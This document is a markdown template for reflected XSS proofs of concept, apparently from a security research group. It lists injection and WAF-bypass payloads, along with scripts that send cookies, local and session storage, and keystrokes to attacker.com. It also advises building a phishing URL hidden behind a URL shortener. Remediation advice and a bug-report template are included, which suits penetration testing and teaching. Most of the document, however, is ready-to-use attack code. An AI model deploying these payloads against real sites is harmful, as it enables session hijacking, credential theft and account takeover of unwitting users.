# Reflected XSS PoC Template

## Vulnerability Overview

**Vulnerability Type:** Reflected Cross-Site Scripting (XSS)  
**Severity:** High  
**CVSS 3.1 Score:** 7.1 (High)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N  
**CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)  

## Description

Reflected XSS occurs when user input is immediately returned by a web application in an HTTP response without proper sanitization or encoding. An attacker can craft a malicious URL containing JavaScript code that executes in the victim's browser when they click the link.

## Vulnerability Discovery

**Affected Endpoint:**
```
https://target.com/search?q=[INJECTION_POINT]
```

**Vulnerable Parameter:** `q` (query parameter)

**Reflection Context:** HTML context (inside `<div>` tag)

## Proof of Concept

### Basic Payload

```html
https://target.com/search?q=<script>alert(document.domain)</script>
```

### Context-Specific Payloads

#### HTML Context
```html
https://target.com/search?q="><script>alert('XSS')</script>
```

#### JavaScript Context
```javascript
https://target.com/search?q=';alert(document.domain);//
```

#### Attribute Context
```html
https://target.com/search?q=" onload="alert(document.domain)
```

#### Event Handler Context
```html
https://target.com/search?q=x" onerror="alert(1)" x="
```

### Advanced Exploitation

#### Cookie Theft Payload
```html
<script>
fetch('https://attacker.com/collect?cookie=' + encodeURIComponent(document.cookie));
</script>
```

**Full URL:**
```
https://target.com/search?q=<script>fetch('https://attacker.com/collect?cookie='%2BencodeURIComponent(document.cookie));</script>
```

#### Session Hijacking
```html
<script>
var xhr = new XMLHttpRequest();
xhr.open('POST', 'https://attacker.com/steal', true);
xhr.setRequestHeader('Content-Type', 'application/json');
xhr.send(JSON.stringify({
  cookies: document.cookie,
  localStorage: JSON.stringify(localStorage),
  sessionStorage: JSON.stringify(sessionStorage),
  url: window.location.href
}));
</script>
```

#### Keylogger Injection
```html
<script>
document.onkeypress = function(e) {
  fetch('https://attacker.com/log?key=' + e.key);
};
</script>
```

## Step-by-Step Exploitation

1. **Identify Reflection Point**
   ```bash
   # Test with unique marker
   curl -v "https://target.com/search?q=UNIQUE_MARKER_12345"
   # Look for UNIQUE_MARKER_12345 in response
   ```

2. **Determine Context**
   - Check if input is reflected in HTML, JavaScript, or attribute
   - View page source to identify exact location

3. **Test Basic Payload**
   ```html
   https://target.com/search?q=<script>alert(1)</script>
   ```

4. **Bypass Filters (if blocked)**
   ```html
   # Case variation
   <ScRiPt>alert(1)</sCrIpT>
   
   # Event handlers
   <img src=x onerror=alert(1)>
   <svg onload=alert(1)>
   
   # Encoding
   <script>alert(String.fromCharCode(88,83,83))</script>
   
   # Tag variations
   <iframe src="javascript:alert(1)">
   <body onload=alert(1)>
   ```

5. **Craft Final Exploit**
   - Create convincing phishing URL
   - Use URL shortener to hide payload
   - Test in clean browser session

## Impact Assessment

**Confidentiality:** High - Attacker can steal session tokens, cookies, and sensitive data  
**Integrity:** High - Attacker can modify page content, perform actions as victim  
**Availability:** Low - Generally doesn't affect availability

**Attack Scenarios:**
- Session hijacking via cookie theft
- Credential harvesting through fake login forms
- Defacement and phishing attacks
- Malware distribution
- Keylogging and data exfiltration

## Remediation

### Immediate Fixes

1. **Output Encoding**
   ```python
   # Python/Flask example
   from markupsafe import escape
   
   @app.route('/search')
   def search():
       query = escape(request.args.get('q', ''))
       return f'<div>Results for: {query}</div>'
   ```

2. **Content Security Policy (CSP)**
   ```http
   Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'
   ```

3. **Input Validation**
   ```javascript
   // Node.js example
   const validator = require('validator');
   
   app.get('/search', (req, res) => {
     const query = validator.escape(req.query.q);
     res.send(`<div>Results for: ${query}</div>`);
   });
   ```

### Long-Term Solutions

1. **Use Framework Auto-Escaping**
   - React: JSX auto-escapes by default
   - Angular: Template binding auto-escapes
   - Vue: Mustache syntax auto-escapes

2. **HTTP-Only Cookies**
   ```http
   Set-Cookie: sessionid=abc123; HttpOnly; Secure; SameSite=Strict
   ```

3. **X-XSS-Protection Header**
   ```http
   X-XSS-Protection: 1; mode=block
   ```

4. **Regular Security Audits**
   - Automated scanning with OWASP ZAP, Burp Suite
   - Manual code review
   - Penetration testing

## Testing Tools

```bash
# XSStrike - Advanced XSS scanner
python3 xsstrike.py -u "https://target.com/search?q=test"

# Burp Suite - Manual testing
# Use Intruder with XSS payloads list

# OWASP ZAP
zap-cli quick-scan -s xss https://target.com

# Custom fuzzing with ffuf
ffuf -u "https://target.com/search?q=FUZZ" -w xss-payloads.txt -mc 200
```

## References

- **OWASP:** https://owasp.org/www-community/attacks/xss/
- **CWE-79:** https://cwe.mitre.org/data/definitions/79.html
- **PortSwigger XSS:** https://portswigger.net/web-security/cross-site-scripting
- **HackerOne Reports:** Search for "reflected XSS" on HackerOne Hacktivity

## Report Template

```markdown
**Title:** Reflected XSS in [Endpoint] via [Parameter]

**Severity:** High (CVSS 7.1)

**Description:**
The application reflects user input in [parameter] without proper sanitization, 
allowing an attacker to inject arbitrary JavaScript code.

**Steps to Reproduce:**
1. Navigate to: https://target.com/search
2. Enter payload: <script>alert(document.domain)</script>
3. Observe JavaScript execution in browser

**Impact:**
- Session hijacking
- Cookie theft
- Credential harvesting
- Account takeover

**Proof of Concept:**
[URL with payload]

**Remediation:**
Implement proper output encoding using [framework-specific method]
Add Content-Security-Policy headers
```

## Payload Collection

```javascript
// Basic alerts
<script>alert(1)</script>
<svg/onload=alert(1)>
<img src=x onerror=alert(1)>

// Filter bypasses
<script>alert(String.fromCharCode(88,83,83))</script>
<svg><script>alert&#40;1)</script>
<iframe src="javascript:alert(1)">

// WAF bypasses
<sCrIpT>alert(1)</sCrIpT>
<script>eval(atob('YWxlcnQoMSk='))</script>
<svg/onload=eval(atob('YWxlcnQoMSk='))>

// Data exfiltration
<script>fetch('https://attacker.com?d='+document.cookie)</script>
<img src=x onerror="this.src='https://attacker.com?c='+document.cookie">
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
